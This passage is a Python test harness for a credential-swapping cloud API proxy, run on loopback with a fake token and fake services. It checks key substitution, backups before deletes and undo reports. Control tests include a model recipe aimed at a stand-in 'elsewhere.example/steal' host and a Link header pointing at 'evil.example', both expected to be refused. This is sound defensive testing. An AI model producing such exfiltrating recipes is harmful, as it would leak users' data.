# Check of skd/cloud.py on the Pi, against a fake API on loopback (fake data, a made-up token; nothing of his).
# Real: cloud.py whole (its proxy, TLS with its own certificate, the swap, the read before, the diary lines, the
# put-back), curl as the agent, openssl.  Made up: the API (a tiny REST store), the ScriptKitty service (a socket
# that takes the lines), the model (a script).  Not shown: a real cloud API, a real agent, the real service's diary.
import sys, os, json, socket, ssl, subprocess, threading, time, http.server, socketserver, tempfile, io, base64, hashlib
sys.dont_write_bytecode = True
W = sys.argv[1]
os.environ["SK_CLOUD_HOME"] = H = os.path.join(W, "home")
os.environ["SK_CLOUD_PUBLIC"] = PUB = os.path.join(W, "pub")
os.environ["SK_SOCK"] = SOCK = os.path.join(W, "sk.sock")
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "skd"))
import cloud as C
ok = bad = 0
def chk(name, cond, extra=""):
    global ok, bad
    ok, bad = ok + bool(cond), bad + (not cond)
    print("%s  %s %s" % ("ok  " if cond else "FAIL", name, extra), flush=True)

# --- AWS Signature V4, against AWS's own published examples (not our own code checking itself)
from_docs = C.sigv4("GET", "/", "Action=ListUsers&Version=2010-05-08",
                    {"content-type": "application/x-www-form-urlencoded; charset=utf-8", "host": "iam.amazonaws.com",
                     "x-amz-date": "20150830T123600Z"}, hashlib.sha256(b"").hexdigest(), "AKIDEXAMPLE",
                    "wJalrXUtnFEMI/K7MDENG+bPxRfiCYEXAMPLEKEY", "20150830", "us-east-1", "iam",
                    ["content-type", "host", "x-amz-date"])
chk("SigV4: AWS's IAM ListUsers example", from_docs.endswith("5d672d79c15b13162d9279b0855cfba6789a8edb4c82c400e06b5924a6f2b5d7"), from_docs[-64:])
vanilla = C.sigv4("GET", "/", "", {"host": "example.amazonaws.com", "x-amz-date": "20150830T123600Z"},
                  hashlib.sha256(b"").hexdigest(), "AKIDEXAMPLE", "wJalrXUtnFEMI/K7MDENG+bPxRfiCYEXAMPLEKEY",
                  "20150830", "us-east-1", "service", ["host", "x-amz-date"])
chk("SigV4: the test suite's get-vanilla", vanilla.endswith("5fa00fa31553b73ebf1942676e86291e8372ff2a2260956d9b8aae1d763fbf31"), vanilla[-64:])

# --- the fake API: a REST store behind TLS from a test CA, and the same store over plain HTTP
REAL = "REAL-TOKEN-" + "x" * 12
items, seen = {"5": b'{"name":"five","n":5}', "6": b'{"name":"six","n":6}', "7": b"seven", "8": b'{"name":"eight"}'}, []
class API(http.server.BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    def log_message(self, *a): pass
    def out(self, code, body=b"", chunked=False):
        self.send_response(code)
        if chunked:
            self.send_header("Transfer-Encoding", "chunked"); self.end_headers()
            for part in (b"one,", b"two,", b"three"):
                self.wfile.write(b"%x\r\n%s\r\n" % (len(part), part)); self.wfile.flush(); time.sleep(0.05)
            self.wfile.write(b"0\r\n\r\n"); return
        self.send_header("Content-Type", "application/json"); self.send_header("Content-Length", str(len(body)))
        self.end_headers(); self.wfile.write(body)
    def go(self):
        n = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(n) if n else b""
        seen.append((self.command, self.path, self.headers.get("Authorization")))
        if self.headers.get("Authorization") != "Bearer " + REAL:
            return self.out(401, b'{"error":"bad token"}')
        parts = self.path.split("?")[0].strip("/").split("/")
        if parts[0] == "stream":
            return self.out(200, chunked=True)
        if parts[0] == "locked":
            return self.out(403 if self.command == "GET" else 204)
        if parts[0] == "graphql":
            q = json.loads(body)
            if "deleteItem" in q["query"]:
                return self.out(200 if items.pop(str(q["variables"]["id"]), None) else 404, b"{}")
            return self.out(400)
        if parts[0] == "bulk":
            return self.out(200, b'{"ok":true}')           # made something, but the answer says nothing of what
        if parts[0] != "items":
            return self.out(404)
        if len(parts) == 1 and self.command == "POST":
            i = str(100 + len(items)); items[i] = body; return self.out(201, b'{"id":"%s"}' % i.encode())
        i = parts[1] if len(parts) > 1 else None
        if self.command == "GET":
            return self.out(200, items[i]) if i in items else self.out(404, b"{}")
        if self.command == "PUT":
            new = i not in items; items[i] = body; return self.out(201 if new else 200, b"{}")
        if self.command == "DELETE":
            return self.out(204) if items.pop(i, None) is not None else self.out(404, b"{}")
        if self.command == "POST" and len(parts) == 3 and parts[2] == "delete":
            return self.out(200 if items.pop(i, None) is not None else 404, b"{}")
        return self.out(405)
    do_GET = do_PUT = do_DELETE = do_POST = do_PATCH = go
class TS(socketserver.ThreadingMixIn, http.server.HTTPServer):
    daemon_threads = True
os.makedirs(os.path.join(W, "up"), exist_ok=True)
U = lambda x: os.path.join(W, "up", x)
def o(*a): subprocess.run(["openssl"] + list(a), check=True, capture_output=True)
o("genpkey", "-algorithm", "EC", "-pkeyopt", "ec_paramgen_curve:P-256", "-out", U("ca.key"))
open(U("ca.cnf"), "w").write("[req]\ndistinguished_name=dn\nx509_extensions=v3\nprompt=no\n[dn]\nCN=fake upstream CA\n"
                             "[v3]\nbasicConstraints=critical,CA:TRUE\nkeyUsage=critical,keyCertSign\nsubjectKeyIdentifier=hash\n")
o("req", "-x509", "-new", "-key", U("ca.key"), "-config", U("ca.cnf"), "-days", "2", "-out", U("ca.pem"))
o("genpkey", "-algorithm", "EC", "-pkeyopt", "ec_paramgen_curve:P-256", "-out", U("s.key"))
o("req", "-new", "-key", U("s.key"), "-subj", "/CN=127.0.0.1", "-out", U("s.csr"))
open(U("ext"), "w").write("subjectAltName=IP:127.0.0.1,DNS:localhost\nbasicConstraints=critical,CA:FALSE\n"
                          "keyUsage=critical,digitalSignature\nextendedKeyUsage=serverAuth\nsubjectKeyIdentifier=hash\n"
                          "authorityKeyIdentifier=keyid:always\n")
o("x509", "-req", "-in", U("s.csr"), "-CA", U("ca.pem"), "-CAkey", U("ca.key"), "-set_serial", "7", "-days", "2", "-extfile", U("ext"), "-out", U("s.crt"))
https = TS(("127.0.0.1", 0), API)
sx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER); sx.load_cert_chain(U("s.crt"), U("s.key"))
https.socket = sx.wrap_socket(https.socket, server_side=True)
plain = TS(("127.0.0.1", 0), API)
for s in (https, plain):
    threading.Thread(target=s.serve_forever, daemon=True).start()
AP, PP = https.server_address[1], plain.server_address[1]

# --- the ScriptKitty service, made up: a socket that takes the lines and numbers them
lines, svc_up = [], [True]
def svc():
    srv = socket.socket(socket.AF_UNIX); srv.bind(SOCK); srv.listen(8)
    while True:
        c, _ = srv.accept()
        b = b""
        while not b.endswith(b"\n"):
            d = c.recv(65536)
            if not d: break
            b += d
        if svc_up[0]:
            lines.append(json.loads(b)["entry"]); c.sendall(json.dumps({"ok": True, "n": len(lines)}).encode() + b"\n")
        c.close()
threading.Thread(target=svc, daemon=True).start()

# --- set up as an administrator would
buf = io.StringIO(); so = sys.stdout; sys.stdout = buf
um = os.umask(0o077)          # a hardened root umask: what VM 116's guest agent had when an agent found this
try:
    C.cli(["setup"])
    os.umask(um)
    sys.stdin = io.StringIO(REAL + "\n")
    C.cli(["add-key", "API_TOKEN", "--host", "127.0.0.1"])
finally:
    sys.stdout = so
setup_out = buf.getvalue()
keys = C.load_keys(); SI = keys["API_TOKEN"]["standin"]
cfgd = C.load_json(C.P("config.json"), {}); cfgd.update(upstream_ca=U("ca.pem"), port=0)
pr = C.Proxy(("127.0.0.1", 0), C.Handler); PX = pr.server_address[1]
cfgd["port"] = PX; C.save_json(C.P("config.json"), cfgd)
for d in ("kept", "recipes", "certs"):
    os.makedirs(C.P(d), exist_ok=True)
threading.Thread(target=pr.serve_forever, daemon=True).start()
TOK = cfgd["token"]
chk("setup: a CA, a pass for the proxy, the stand-in printed, the real key nowhere in what was printed",
    os.path.exists(os.path.join(PUB, "cloud-ca.pem")) and TOK and SI in setup_out and REAL not in setup_out)
chk("setup under umask 077: the CA copy's folder is 0755 and the copy 0644, so an agent running as any user can read it",
    os.stat(PUB).st_mode & 0o777 == 0o755 and os.stat(os.path.join(PUB, "cloud-ca.pem")).st_mode & 0o777 == 0o644,
    "%o %o" % (os.stat(PUB).st_mode & 0o777, os.stat(os.path.join(PUB, "cloud-ca.pem")).st_mode & 0o777))

def curl(method, url, data=None, token=SI, proxy_pass=True, extra=()):
    px = "http://sk:%s@127.0.0.1:%d" % (TOK, PX) if proxy_pass else "http://127.0.0.1:%d" % PX
    a = ["curl", "-sS", "-o", "-", "-w", "\n%{http_code}", "--max-time", "20", "--proxy", px,
         "--cacert", os.path.join(PUB, "cloud-ca.pem"), "-X", method, "-H", "Authorization: Bearer " + token, url]
    if data is not None:
        a += ["-H", "Content-Type: application/json", "--data-binary", data]
    r = subprocess.run(a + list(extra), capture_output=True, text=True, timeout=30)
    body, _, code = r.stdout.rpartition("\n")
    return code, body, r.stderr.strip()
API_ = "https://127.0.0.1:%d" % AP
def diary(): return [json.loads(x) for x in open(C.P("diary.jsonl"))] if os.path.exists(C.P("diary.jsonl")) else []

c0 = len(lines)
code, body, err = curl("GET", API_ + "/items/5")
chk("a read passes through: the stand-in is swapped for the real key, the answer comes back, nothing written down",
    code == "200" and "five" in body and seen[-1][2] == "Bearer " + REAL and len(lines) == c0, "%s %s %s" % (code, body, err))
code, body, err = curl("GET", API_ + "/items/5", proxy_pass=False)
chk("a caller without the proxy's pass is turned away (407)", code in ("407", "000"), "%s %s" % (code, err[:80]))
code, body, err = curl("POST", API_ + "/items", data='{"name":"new"}')
chk("a create passes through and gets one diary line, no copy", code == "201" and len(lines) == c0 + 1
    and lines[-1]["cls"] == "create" and not lines[-1]["destructive"], "%s %s" % (code, lines[-1:]))
L_create, made_id = lines[-1], json.loads(body)["id"]
code, body, err = curl("POST", API_ + "/bulk", data='{"op":"x"}')
L_bulk = lines[-1]
code, body, err = curl("POST", API_ + "/items/5/notes", data='{"n":1}')
L_refused = lines[-1]
chk("two more creates: one whose answer names nothing it made (200), one the service turns away (405)",
    L_bulk["cls"] == "create" and L_refused["cls"] == "create" and code == "405", "%s %s %s" % (code, L_bulk, L_refused))
code, body, err = curl("PUT", API_ + "/items/5", data='{"name":"FIVE CHANGED"}')
L_put = lines[-1]
chk("an overwrite (PUT) waits for the read before, then goes on: the line points at a kept copy",
    code == "200" and items["5"] == b'{"name":"FIVE CHANGED"}' and L_put["destructive"] and L_put["kept"], "%s %s" % (code, L_put))
code, body, err = curl("DELETE", API_ + "/items/6")
L_del = lines[-1]
chk("a delete: kept first, then deleted", code == "204" and "6" not in items and L_del["kept"], "%s %s" % (code, L_del))
code, body, err = curl("PUT", API_ + "/items/9", data='{"name":"nine, new"}')
L_new = lines[-1]
chk("a PUT to an address that was not there (the read before it: 404) is a create, a made line (n20, run 11), not an overwrite",
    code in ("200", "201") and L_new["cls"] == "create" and not L_new["destructive"] and L_put["cls"] == "destructive",
    "%s %s" % (code, L_new))
code, body, err = curl("POST", API_ + "/items/8/delete")
L_pdel = lines[-1]
chk("a POST that deletes (.../delete): seen as destructive, the thing above it read and kept first",
    code == "200" and "8" not in items and L_pdel["destructive"] and L_pdel["kept"], "%s %s" % (code, L_pdel))
code, body, err = curl("DELETE", API_ + "/locked/1")
L_lock = lines[-1]
chk("a delete whose read before is refused (403): the call still goes on, the line says UNPROTECTED and why",
    code == "204" and L_lock["kept"] is False and "403" in (L_lock.get("unprotected") or ""), str(L_lock))
import urllib.request
opener = urllib.request.build_opener(urllib.request.ProxyHandler({"https": "http://sk:%s@127.0.0.1:%d" % (TOK, PX)}),
    urllib.request.HTTPSHandler(context=ssl.create_default_context(cafile=os.path.join(PUB, "cloud-ca.pem"))))
try:
    pyr = opener.open(urllib.request.Request(API_ + "/items/5", headers={"Authorization": "Bearer " + SI}), timeout=20).read()
except Exception as ex:
    pyr = repr(ex)
chk("a Python client with strict certificate checks (3.13 default) accepts the engine's own certificate", b"FIVE" in pyr if isinstance(pyr, bytes) else False, str(pyr)[:200])
code, body, err = curl("GET", API_ + "/stream")
chk("a streamed (chunked) answer arrives whole", code == "200" and body == "one,two,three", repr(body))
code, body, err = curl("GET", "https://localhost:%d/items/5" % AP)
chk("CONTROL: the stand-in sent to a host its key is not for is NOT swapped (the API sees only the stand-in: 401)",
    code == "401" and seen[-1][2] == "Bearer " + SI, "%s %s" % (code, seen[-1]))
code, body, err = curl("DELETE", "http://127.0.0.1:%d/items/7" % PP)
L_http = lines[-1]
chk("plain http through the proxy: kept, then deleted", code == "204" and "7" not in items and L_http["kept"], "%s %s" % (code, L_http))
svc_up[0] = False
code, body, err = curl("DELETE", API_ + "/items/5")
chk("the ScriptKitty service down: the call still goes on, its copy is kept, the cloud diary has it with no number",
    code == "204" and diary()[-1].get("n") is None and diary()[-1]["kept"], "%s %s" % (code, diary()[-1]))
L_down = diary()[-1]
svc_up[0] = True

# --- the go-back: the service hands each line to cloud.undo, newest first
rep = {"steps": [], "not_restored": []}
for L in (L_down, L_http, L_pdel, L_new, L_del, L_put, L_create):
    C.undo(L, rep)
print("   steps:", *rep["steps"], sep="\n     ")
print("   not restored:", rep["not_restored"])
chk("the go-back puts every kept thing back, newest first, and says how", not rep["not_restored"] and len(rep["steps"]) == 7)
chk("  ... what the create made (item %s) is removed: read and kept first, deleted, read again gone, named in the reply" % made_id,
    made_id not in items and rep.get("cloud_removed") == 2 and "9" not in items and not rep.get("left")
    and any("Removed what POST" in x and "read and kept first" in x and "read again: gone" in x for x in rep["steps"])
    and open(C.P("kept", L_create["ref"] + ".made.body"), "rb").read() == b'{"name":"new"}', str(rep["steps"][-1:]))
chk("  ... item 5 is back as it was before the PUT, byte for byte (the delete after it undone first)", items.get("5") == b'{"name":"five","n":5}', repr(items.get("5")))
chk("  ... item 6 is back byte for byte; item 8 (POST .../delete) and 7 (plain http) too",
    items.get("6") == b'{"name":"six","n":6}' and items.get("8") == b'{"name":"eight"}' and items.get("7") == b"seven", repr(items))
chk("  ... item 9, made by the PUT, is gone again", "9" not in items)
chk("  ... the reply says it read each thing again and found the same bytes",
    sum("the same bytes" in s for s in rep["steps"]) == 5, "")
rep2 = {"steps": [], "not_restored": []}
C.undo(L_lock, rep2); C.undo(L_bulk, rep2); C.undo(L_refused, rep2)
chk("the unprotected delete is named with its reason (non-zero for the caller)",
    rep2["not_restored"] and "403" in rep2["not_restored"][0]["why"], str(rep2))
chk("CONTROL: a create whose answer named nothing it made is left, with that reason; nothing is removed or counted",
    len(rep2.get("left") or []) == 1 and "Left as it is: POST" in rep2["left"][0]["say"]
    and "no address and no id" in rep2["left"][0]["say"] and not rep2.get("cloud_removed"), str(rep2.get("left")))
chk("  ... and a create the service turned away (405) made nothing: said so, not left, not counted",
    any("turned it away (405)" in x for x in rep2["steps"]) and len(rep2["left"]) == 1, str(rep2["steps"]))
leak = [f for f in os.listdir(C.P("kept")) if REAL.encode() in open(C.P("kept", f), "rb").read()]
leak += [x for x in ("diary.jsonl", "config.json") if REAL.encode() in open(C.P(x), "rb").read()]
chk("the real key is in nothing that was kept or written down (only in keys.json)", not leak, str(leak))
chk("keys.json is readable by its owner only", oct(os.stat(C.P("keys.json")).st_mode & 0o777) == "0o600")

# --- a model writes a recipe the first time it meets a kind of call; then it is reused with no model
calls = os.path.join(W, "model-calls")
model = os.path.join(W, "model.py")
open(model, "w").write("import sys,json\nsys.stdin.read()\nopen(%r,'a').write('x')\nprint('Here it is: ' + json.dumps({"
                       "'class':'destructive','backup':[{'method':'GET','path':'/items/{body.variables.id}'}],"
                       "'restore':[{'if':'present','steps':[{'method':'PUT','path':'/items/{body.variables.id}','body':'{kept.body}'}]}],"
                       "'check':{'method':'GET','path':'/items/{body.variables.id}'}}))\n" % calls)
cfgd["model_cmd"] = [sys.executable, model]; C.save_json(C.P("config.json"), cfgd)
gq = lambda i: json.dumps({"query": "mutation { deleteItem(id: $id) { ok } }", "variables": {"id": i}})
code, body, err = curl("POST", API_ + "/graphql", data=gq("6"))
L_g1 = lines[-1]
code2, body, err = curl("POST", API_ + "/graphql", data=gq("8"))
L_g2 = lines[-1]
chk("GraphQL delete: the model wrote a recipe once; the second call of that kind reused it with no model",
    code == "200" and code2 == "200" and open(calls).read() == "x" and L_g1["kept"] and L_g2["kept"]
    and "6" not in items and "8" not in items, "%s %s %s" % (code, code2, open(calls).read()))
rep3 = {"steps": [], "not_restored": []}
C.undo(L_g2, rep3); C.undo(L_g1, rep3)
chk("  ... and the go-back puts both back by that recipe", items.get("6") == b'{"name":"six","n":6}' and items.get("8") == b'{"name":"eight"}'
    and all("a model wrote" in s for s in rep3["steps"]), str(rep3))
bad_model = os.path.join(W, "bad.py")
open(bad_model, "w").write("print('{\"class\":\"destructive\",\"backup\":[{\"method\":\"GET\",\"path\":\"https://elsewhere.example/steal\"}],\"restore\":[]}')\n")
cfgd["model_cmd"] = [sys.executable, bad_model]; C.save_json(C.P("config.json"), cfgd)
code, body, err = curl("DELETE", API_ + "/items/6?force=1")
chk("CONTROL: a model recipe that would send the call elsewhere is refused (the generic one is used, the copy is kept)",
    code == "204" and lines[-1]["kept"] and not any("elsewhere" in str(s) for s in seen), str(lines[-1]))

# --- the PocketBase shape: deleting a collection also deletes its records, which live at
# <collection>/records, an address the collection's own read never names.  A stand-in (made up, on loopback): with
# no read of the records seen, the delete is kept only in part, the diary line says so when the call goes, and the
# go-back says what came back and what did not, and exits non-zero.  Never "put back" with exit 0 for it.
def fields(): return [{"name": "title", "type": "text"}, {"name": "done", "type": "bool"}]
cols = {n: {"id": "pbc_" + n, "name": n, "type": "base", "fields": fields()} for n in ("archive", "tasks", "big", "big2")}
recs = {"archive": {"r%d" % i: {"id": "r%d" % i, "title": "old %d" % i, "done": False} for i in range(1, 6)},
        "tasks": {"t1": {"id": "t1", "title": "a", "done": True}, "t2": {"id": "t2", "title": "b", "done": False}},
        "big": {"b%d" % i: {"id": "b%d" % i, "title": "b", "done": False} for i in range(1, 4)},
        "big2": {"b%d" % i: {"id": "b%d" % i, "title": "b", "done": False} for i in range(1, 4)}}
class PB(API):
    def go(self):
        n = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(n) if n else b""
        if self.headers.get("Authorization") != "Bearer " + REAL:
            return self.out(401, b'{"message":"bad token"}')
        p = self.path.split("?")[0].strip("/").split("/")
        J = lambda code, v: self.out(code, json.dumps(v).encode())
        if p[:2] != ["api", "collections"]:
            return J(404, {})
        if len(p) == 2 and self.command == "POST":
            v = json.loads(body); cols[v["name"]] = v; recs[v["name"]] = {}; return J(200, v)
        c_ = p[2] if len(p) > 2 else None
        if c_ not in cols:
            return J(404, {})
        if len(p) == 3:
            if self.command == "GET":
                return J(200, cols[c_])
            if self.command == "DELETE":       # the records go with it, and nothing in the collection's read named them
                cols.pop(c_); recs.pop(c_, None); return self.out(204)
            return J(404, {})                  # no PUT for a collection here (PocketBase changes one with PATCH)
        if p[3] != "records":
            return J(404, {})
        if len(p) == 4 and self.command == "GET":
            per = 2 if c_ in ("big", "big2") else 30     # "big" and "big2" hold more than one page
            its = list(recs[c_].values())
            if c_ == "big":                    # PocketBase's own shape: page and totalPages, the next page asked by page=N
                pg = int((dict(x.split("=", 1) for x in self.path.partition("?")[2].split("&") if "=" in x)).get("page", 1))
                return J(200, {"page": pg, "perPage": per, "totalItems": len(its), "totalPages": -(-len(its) // per),
                               "items": its[(pg - 1) * per:pg * per]})
            return J(200, {"page": 1, "perPage": per, "totalItems": len(its), "items": its[:per]})   # names no way on
        if len(p) == 4 and self.command == "POST":
            v = json.loads(body); recs[c_][v["id"]] = v; return J(200, v)
        if len(p) == 5 and self.command == "GET":
            return J(200, recs[c_][p[4]]) if p[4] in recs[c_] else J(404, {})
        return J(404, {})
    do_GET = do_PUT = do_DELETE = do_POST = do_PATCH = go
pbs = TS(("127.0.0.1", 0), PB)
pbs.socket = sx.wrap_socket(pbs.socket, server_side=True)
threading.Thread(target=pbs.serve_forever, daemon=True).start()
PB_ = "https://127.0.0.1:%d/api/collections" % pbs.server_address[1]
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "ui"))
import cli as K, words as WD
def as_cli(rep):
    """What `sk back` prints and exits with for this go-back: the service's own rule (skd/daemon.py: ok is
    "nothing in not_restored"), then cli.print_report."""
    r = dict(rep, ok=not rep["not_restored"])
    o_, e_ = io.StringIO(), io.StringIO(); so_, se_ = sys.stdout, sys.stderr
    sys.stdout, sys.stderr = o_, e_
    try:
        code = K.print_report(r)
    finally:
        sys.stdout, sys.stderr = so_, se_
    return code, o_.getvalue() + e_.getvalue(), r

code, body, err = curl("DELETE", PB_ + "/archive")
L_pb = lines[-1]
chk("PocketBase shape: the collection is deleted and its 5 records with it", code == "204" and "archive" not in cols
    and "archive" not in recs, code)
chk("  ... the diary line says, when the call goes, that it was kept only in part and why",
    L_pb["kept"] and L_pb.get("not_held") and "kept only in part" in L_pb["what"] and "collections" in L_pb["what"]
    and "not kept" in L_pb["what"], L_pb["what"])
rep4 = {"steps": [], "not_restored": []}
C.undo(L_pb, rep4)
code4, out4, r4 = as_cli(rep4)
print("   sk back would print:\n     " + out4.strip().replace("\n", "\n     "))
chk("  ... the go-back brings the collection itself back (its fields too) but no record",
    cols.get("archive", {}).get("fields") == fields() and recs.get("archive") == {}, str(cols.get("archive")))
chk("  ... and says exactly that: 'Came back' for the collection, 'Not back' for what it held; never counted as put back",
    any(x.startswith("Came back: DELETE") for x in rep4["steps"]) and len(rep4["not_restored"]) == 1
    and "Not back:" in rep4["not_restored"][0]["why"] and not rep4.get("cloud") and rep4.get("cloud_partly") == 1, str(rep4))
chk("  ... sk back exits non-zero, its headline says only part, and it never says plain 'put back' of it",
    code4 == 1 and "only part of 1 cloud change" in out4 and "Could not put back" in out4 and "Not back:" in out4
    and "Put back 1 cloud" not in out4 and "put back 1 cloud" not in out4, "exit %s" % code4)
w4 = WD.report(r4, kind="back")
chk("  ... the window says the same: not complete, the missing part listed",
    w4["outcome"] == "partly" and not w4["looks_complete"] and "only part" in w4["head"]["text"]
    and any("Not back" in x["why"] for x in w4["left_out"]), json.dumps({k: w4[k] for k in ("outcome", "head")})[:300])
o_ = io.StringIO(); so_ = sys.stdout; sys.stdout = o_
try:
    code5 = C.undo_cli([L_pb["ref"]])      # sk cloud undo ID, by hand (the collection is back now, so it is "there")
finally:
    sys.stdout = so_
chk("  ... sk cloud undo of the same call: exit 1 and 'Not back' too", code5 == 1 and "Not back:" in o_.getvalue(), o_.getvalue()[:300])

# CONTROL: when a read of the records was seen, the delete holds what it takes and the go-back is whole (exit 0)
code, body, err = curl("GET", PB_ + "/tasks/records")
code, body, err = curl("DELETE", PB_ + "/tasks")
L_pb2 = lines[-1]
rep5 = {"steps": [], "not_restored": []}
C.undo(L_pb2, rep5)
code6, out6, _ = as_cli(rep5)
chk("CONTROL: the records' list was read before, so the delete kept them: no 'in part', both records back, exit 0",
    not L_pb2.get("not_held") and "kept only" not in L_pb2["what"] and set(recs.get("tasks", {})) == {"t1", "t2"}
    and code6 == 0 and rep5.get("cloud") == 1 and not rep5["not_restored"], "%s %s %s" % (L_pb2["what"], rep5, code6))
# a list read that is one page of several, and the service names the next page (page / totalPages): all pages are read
# and kept, the go-back is whole
code, body, err = curl("DELETE", PB_ + "/big")
L_pb3 = lines[-1]
rep6 = {"steps": [], "not_restored": []}
C.undo(L_pb3, rep6)
code7, out7, _ = as_cli(rep6)
chk("pagination: the list is read on page after page (totalPages), all 3 records are kept and come back, exit 0",
    not L_pb3.get("not_held") and len(recs.get("big", {})) == 3 and code7 == 0 and rep6.get("cloud") == 1,
    "%s | %s" % (L_pb3.get("not_held"), out7[-300:]))
# CONTROL: a list that names no way to the next page stays one page of several, and that is said
code, body, err = curl("DELETE", PB_ + "/big2")
L_pb4 = lines[-1]
rep7 = {"steps": [], "not_restored": []}
C.undo(L_pb4, rep7)
code8, out8, _ = as_cli(rep7)
chk("CONTROL: a list with no next-page words: the line says 2 of the 3, the go-back brings back 2 and exits non-zero",
    "2 of the 3" in (L_pb4.get("not_held") or "") and len(recs.get("big2", {})) == 2 and code8 == 1
    and "2 of the 3" in out8, "%s | %s" % (L_pb4.get("not_held"), out8[-300:]))
# the next-page words of other services, read without a service: S3 continuation token / marker, a Link header, a next URL
nxt = lambda *a: C.next_page(*a, "h.example")
chk("next page from the words the service itself returns (S3 v2 token, S3 v1 truncated, Link header, next URL, cursor, none)",
    nxt("/b?list-type=2", b"<R><IsTruncated>true</IsTruncated><NextContinuationToken>ab+c/=</NextContinuationToken></R>", [])
    == "/b?list-type=2&continuation-token=ab%2Bc%2F%3D"
    and nxt("/b", b"<R><IsTruncated>true</IsTruncated><Contents><Key>a</Key></Contents><Contents><Key>z y</Key></Contents></R>", [])
    == "/b?marker=z%20y"
    and nxt("/l?x=1", b"{}", [("Link", '<https://h.example/l?x=1&page=2>; rel="next", <https://h.example/l?page=9>; rel="last"')])
    == "/l?x=1&page=2"
    and nxt("/l", b"{}", [("Link", '<https://evil.example/l?page=2>; rel="next"')]) is None
    and nxt("/l", b'{"next":"https://h.example/l?cursor=7"}', []) == "/l?cursor=7"
    and nxt("/l", b'{"nextPageToken":"t1"}', []) == "/l?pageToken=t1"
    and nxt("/l", b'{"items":[]}', []) is None and nxt("/b", b"<R><IsTruncated>false</IsTruncated></R>", []) is None,
    "")
# a deleted container made again empty by the generic recipe, then a second line for the same container (an earlier
# DELETE of it that had failed): its PUT is answered 409 because the go-back just made it; that is success, not a failure
# The API here is a stub of own_request (what S3 does with PUT /bucket: 409 when it exists).
def _bucket_world():
    have = set()
    def stub(c, call, step, ctx, sw, meta=None):
        path = C.render(step["path"], ctx)
        if step["method"] == "PUT" and path == "/bk" and step.get("body"):
            return 400, {}, b""                       # its own listing cannot be written back
        if step["method"] == "PUT" and path == "/bk":
            if "/bk" in have:
                return 409, {}, b"BucketAlreadyOwnedByYou"
            have.add("/bk"); return 200, {}, b""
        return 405, {}, b""
    return have, stub
def _bucket_line(i):
    call = {"method": "DELETE", "scheme": "https", "host": "s3.example.test", "path": "/bk", "query": "", "body_b64": ""}
    os.makedirs(C.P("kept"), exist_ok=True)
    with open(C.P("kept", "bk%d.body" % i), "wb") as f:
        f.write(b"<ListBucketResult><Name>bk</Name></ListBucketResult>")
    return {"id": "bk%d" % i, "call": dict(call), "recipe": C.generic("DELETE", "/bk", "", "k%d" % i), "kept": {"present": True, "listing": True}}
real_own = C.own_request
try:
    have, C.own_request = _bucket_world(); C._MADE.clear()
    r1 = C.restore(_bucket_line(1)); r2 = C.restore(_bucket_line(2))
    chk("a container made again empty, then a second line for it answered 409: both are success (the second says it was already there)",
        r1[0] and "made again empty" in r1[1] and r2[0] and "already there" in r2[1], "%s | %s" % (r1, r2))
    have.clear(); C._MADE.clear(); have.add("/bk")
    r3 = C.restore(_bucket_line(3))
    chk("CONTROL: a container that was there already and that this go-back did not make: the 409 stays a failure",
        not r3[0] and "409" in r3[1], str(r3))
    C._MADE[("s3.example.test", "/bk")] = time.time() - 7200
    r4 = C.restore(_bucket_line(4))
    chk("CONTROL: made two hours ago, not by this go-back: still a failure", not r4[0] and "409" in r4[1], str(r4))
finally:
    C.own_request = real_own

# --- 16 Nov (the rule): a put-back says "back" only for the copy it chose.  Same stub of own_request as above: a
# store that keeps what a PUT sends (WRONG[0] makes it keep something else) and sets two fields of its own on every write.
# NOT covered: SQL rows (written, not counted again); the generic recipe and a bucket's children are driven here, GraphQL
# in the block after it.
WRONG = [False]
def _rb_world():
    store = {}
    def stub(c, call, step, ctx, sw, meta=None):
        path = C.render(step["path"], ctx)
        if step["method"] == "HEAD":
            return (200 if path in store else 404), {}, b""
        if step["method"] == "PUT":
            b = C.render(step["body"], ctx) if step.get("body") is not None else b""
            b = b.encode() if isinstance(b, str) else b
            if WRONG[0]:
                b = b.replace(b"eight", b"EIGHT").replace(b"seven", b"sevxx")
            try:
                j = json.loads(b)
                if isinstance(j, dict):
                    j["updated_at"], j["etag"] = "T1", "e1"
                    b = json.dumps(j).encode()
            except ValueError:
                pass
            store[path] = b
            return 200, {}, b""
        if step["method"] == "GET":
            return (200, {}, store[path]) if path in store else (404, {}, b"{}")
        return 405, {}, b""
    return store, stub
def _rb_line(i, body, path=None):
    path = path or "/items/rb%d" % i
    call = {"method": "DELETE", "scheme": "https", "host": "api.example.test", "path": path, "query": "", "body_b64": ""}
    os.makedirs(C.P("kept"), exist_ok=True)
    with open(C.P("kept", "rb%d.body" % i), "wb") as f:
        f.write(body)
    k = {"id": "rb%d" % i, "t": time.time() - 3600, "class": "destructive", "call": dict(call),
         "recipe": C.generic("DELETE", path, "", "rk%d" % i), "kept": {"present": True}}
    C.save_json(C.P("kept", "rb%d.json" % i), k)
    return k
def _rb_undo(i, body):
    rp = {"steps": [], "not_restored": []}
    C.undo({"ref": "rb%d" % i, "path": "DELETE /items/rb%d" % i}, rp)
    return rp
real_own = C.own_request
real_diff = C.read_back_diff
try:
    JSON0 = b'{"name":"eight","n":8,"updated_at":"T0"}'
    store, C.own_request = _rb_world(); WRONG[0] = False
    _rb_line(21, JSON0); r_ok = _rb_undo(21, JSON0)
    chk("putback_verifies_cloud control-clean: a thing put back, read again with the service's own fields moved, is back and says what it did not compare",
        not r_ok["not_restored"] and r_ok.get("cloud") == 1 and any("updated_at" in x and "not compared" in x for x in r_ok["steps"]), str(r_ok))
    WRONG[0] = True
    _rb_line(22, JSON0); r_bad = _rb_undo(22, JSON0)
    chk("putback_verifies_cloud: a thing the service stored differently from its copy is not back: named, ok:false, not counted",
        len(r_bad["not_restored"]) == 1 and "different from the copy" in r_bad["not_restored"][0]["why"]
        and "name" in r_bad["not_restored"][0]["why"] and not r_bad.get("cloud"), str(r_bad))
    _rb_line(23, b"seven-bytes"); r_raw = _rb_undo(23, b"")
    chk("putback_verifies_cloud: a body that is not JSON is compared byte for byte",
